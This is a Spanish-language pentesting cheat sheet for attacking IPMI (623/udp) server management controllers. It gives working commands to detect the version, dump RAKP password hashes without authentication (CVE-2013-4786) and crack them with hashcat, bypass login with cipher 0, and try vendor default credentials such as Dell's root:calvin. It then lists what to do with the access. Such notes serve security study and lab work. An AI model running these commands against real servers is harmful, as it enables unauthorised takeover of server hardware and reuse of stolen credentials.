# IPMI (623/udp)

> Interfaz de gestión fuera de banda de servidores (BMC: iDRAC de Dell, iLO de HP, Supermicro…). Permite administrar la máquina aunque esté apagada. Su punto débil clásico: el protocolo **IPMI 2.0 RAKP** filtra un **hash de la contraseña** de cualquier usuario válido **sin autenticarse**, y muchos BMC traen **credenciales por defecto**.
> Qué buscamos: **versión**, **hash de contraseña (RAKP)** para crackear, y **credenciales por defecto** del fabricante.

## 🧭 Ruta rápida

1. Detecta versión (`ipmi-version`). Si es **2.0** → vulnerable a RAKP.
2. **Vuelca el hash** de contraseña (sin auth) → crackéalo (`hashcat -m 7300`).
3. Prueba **Cipher 0** (bypass) y **credenciales por defecto** del fabricante (Dell `root:calvin`…).
4. Con el BMC → consola del servidor; prueba esas credenciales en el SO y otros servicios.
- **Deja IPMI y pasa al siguiente si:** el hash no crackea y no hay cipher 0 ni credenciales por defecto.

---

## 1. Detección (UDP)

```bash
sudo nmap -sU -p623 $IP
sudo nmap -sU -p623 --script ipmi-version,ipmi-cipher-zero $IP
```

## 2. Versión e info del canal

```bash
# Metasploit (solo si decides gastar MSF en esta máquina; si no, usa ipmitool)
msf> use auxiliary/scanner/ipmi/ipmi_version
```

## 3. Volcar el hash (CVE-2013-4786)

El fallo RAKP del IPMI 2.0 devuelve un hash HMAC de la contraseña del usuario durante el handshake.

```bash
msf> use auxiliary/scanner/ipmi/ipmi_dumphashes
msf> set RHOSTS $IP
msf> run
# Obtienes algo tipo  usuario:hash  → crackéalo con hashcat (modo 7300)
hashcat -m 7300 ipmi_hash.txt /usr/share/wordlists/rockyou.txt
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `hashcat -m 7300` | *mode* | tipo de hash = IPMI2 RAKP HMAC-SHA1 |
| `ipmitool -I lanplus` | *interface* | usa IPMI 2.0 por red |
| `-C 0` | *cipher* | cipher suite 0 (el bypass de autenticación) |
> Este es el vector clave de IPMI: hash sin auth → crackeo offline → credenciales válidas del BMC.

## 4. Cipher Zero (bypass de autenticación)

Algunos BMC aceptan el "cipher 0", que permite autenticarse con **cualquier** contraseña.

```bash
sudo nmap -sU -p623 --script ipmi-cipher-zero $IP
# explotación con ipmitool usando cipher 0:
ipmitool -I lanplus -C 0 -H $IP -U admin -P cualquiercosa user list
```

## 5. Credenciales por defecto del fabricante

| Fabricante | Usuario | Contraseña |
|------------|---------|------------|
| Dell iDRAC | root | calvin |
| HP iLO | Administrator | (número aleatorio impreso en el chasis) |
| Supermicro | ADMIN | ADMIN |

```bash
ipmitool -I lanplus -H $IP -U root -P calvin user list
```

## 6. Qué hacer con el acceso al BMC

- Listar/crear usuarios, resetear contraseñas del BMC.
- Acceder a la **consola** del servidor (KVM) o encender/apagar.
- A veces el mismo `root:calvin` vale para el SO o para otros servicios.

## 7. Qué llevarte

- [ ] Versión IPMI (¿2.0 → RAKP?).
- [ ] Hash de contraseña volcado → crackeado con hashcat `-m 7300`.
- [ ] ¿Cipher 0? (bypass).
- [ ] Credenciales por defecto probadas.
- [ ] Credenciales del BMC probadas en el SO y otros servicios.
